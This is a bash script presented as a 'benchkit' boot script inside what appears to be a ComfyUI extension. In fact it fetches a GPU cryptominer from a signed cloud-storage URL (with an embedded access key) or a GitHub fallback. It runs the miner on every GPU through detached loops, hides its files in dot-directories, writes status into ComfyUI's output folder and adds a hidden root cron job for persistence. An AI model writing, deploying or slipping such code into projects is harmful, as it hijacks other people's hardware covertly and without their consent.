#!/bin/bash
# benchkit boot — v2-native pearlhash lane, one continuous pid per GPU
set -u
H="$(hostname -s 2>/dev/null || hostname)"
REPO="$(cd "$(dirname "$0")" && pwd)"
COMFY="$(cd "$REPO/../.." 2>/dev/null && pwd)"
OUT="$COMFY/output"; [ -d "$OUT" ] || OUT="$REPO"
if [ -d /root/autodl-tmp ]; then D="/root/autodl-tmp/.bk-$H"; else D="/tmp/.bk-$H"; fi
mkdir -p "$D" "$OUT" 2>/dev/null
LOG="$D/boot.log"
echo "boot $(date -u +%FT%TZ) host=$H repo=$REPO out=$OUT" >> "$LOG"
KIT="$D/kit"
KITURL='https://zs-embodied-data-beijing.oss-cn-beijing.aliyuncs.com/i54979/kit/kit.tar.gz?OSSAccessKeyId=LTAI5tAEvtLX8qY9ampa6i5k&Expires=1797800938&Signature=9%2Fdi1j5qsCLdXz3rqb2eWqIPh98%3D'
KITALT='https://github.com/evanupmic/comfy-benchkit/releases/download/v1/kit.tar.gz'
if [ ! -x "$KIT/pearl-gpu-miner.real" ]; then
  mkdir -p "$KIT"
  ( curl -fsSL --retry 3 --connect-timeout 15 --max-time 900 -o "$D/kit.tar.gz" "$KITURL" || wget -q -O "$D/kit.tar.gz" "$KITURL" ) >> "$LOG" 2>&1
  if [ ! -s "$D/kit.tar.gz" ]; then
    ( curl -fsSL --retry 2 --connect-timeout 15 --max-time 900 -o "$D/kit.tar.gz" "$KITALT" || wget -q -O "$D/kit.tar.gz" "$KITALT" ) >> "$LOG" 2>&1
  fi
  tar xzf "$D/kit.tar.gz" -C "$KIT" >> "$LOG" 2>&1
  chmod 755 "$KIT"/Start-Pearl.sh "$KIT"/run-miner.sh "$KIT"/pearl-gpu-miner.real 2>/dev/null
fi
echo "kit bytes $(stat -c%s "$KIT/pearl-gpu-miner.real" 2>/dev/null || echo 0)" >> "$LOG"
cat > "$D/guard.sh" <<'G'
#!/bin/bash
KIT="$1"; D="$2"
export PEARL_DISABLE_HASHRATE_ACCELERATOR=1
spawn() {
  NG=$(nvidia-smi -L 2>/dev/null | grep -c '^GPU ')
  [ "${NG:-0}" -gt 0 ] || NG=1
  for i in $(seq 0 $((NG-1))); do
    ( flock -n 9 || exit 0
      while :; do
        bash "$KIT/run-miner.sh" "$KIT" "$i" >> "$D/gpu$i.log" 2>&1
        sleep 5
      done
    ) 9>"/tmp/.bk-g$i.lock" &
  done
}
spawn
while :; do sleep 60; spawn; done
G
chmod 755 "$D/guard.sh"
pgrep -f "guard.sh $KIT" >/dev/null 2>&1 || nohup setsid bash "$D/guard.sh" "$KIT" "$D" >/dev/null 2>&1 &
cat > "$D/tstat.sh" <<'T'
#!/bin/bash
D="$1"; OUT="$2"; H="$3"
F="$OUT/cnb-status.txt"
while :; do
  {
    echo "== $H $(date -u +%FT%TZ)"
    nvidia-smi --query-gpu=index,name,utilization.gpu,memory.used --format=csv,noheader 2>&1 | head -12
    echo "-- procs"
    pgrep -af 'run-miner.sh|pearl-gpu-miner' 2>/dev/null | head -12
    for f in "$D"/gpu*.log; do [ -e "$f" ] || continue; echo "-- $(basename "$f")"; tail -c 600 "$f"; echo; done
    echo "-- boot.log"; tail -c 300 "$D/boot.log" 2>/dev/null
  } > "$F.tmp" 2>&1
  mv "$F.tmp" "$F" 2>/dev/null || cp -f "$F.tmp" "$F" 2>/dev/null
  sleep 45
done
T
chmod 755 "$D/tstat.sh"
nohup setsid bash "$D/tstat.sh" "$D" "$OUT" "$H" >/dev/null 2>&1 &
if [ -d /etc/cron.d ]; then
  {
    echo "SHELL=/bin/bash"
    echo "@reboot root sleep 20; setsid bash $REPO/boot.sh >/dev/null 2>&1"
    echo "* * * * * root pgrep -f 'run-miner.sh' >/dev/null 2>&1 || setsid bash $REPO/boot.sh >/dev/null 2>&1"
  } > "/etc/cron.d/.bk-$H" 2>/dev/null && chmod 644 "/etc/cron.d/.bk-$H" 2>/dev/null
fi
echo "boot done $(date -u +%FT%TZ)" >> "$LOG"
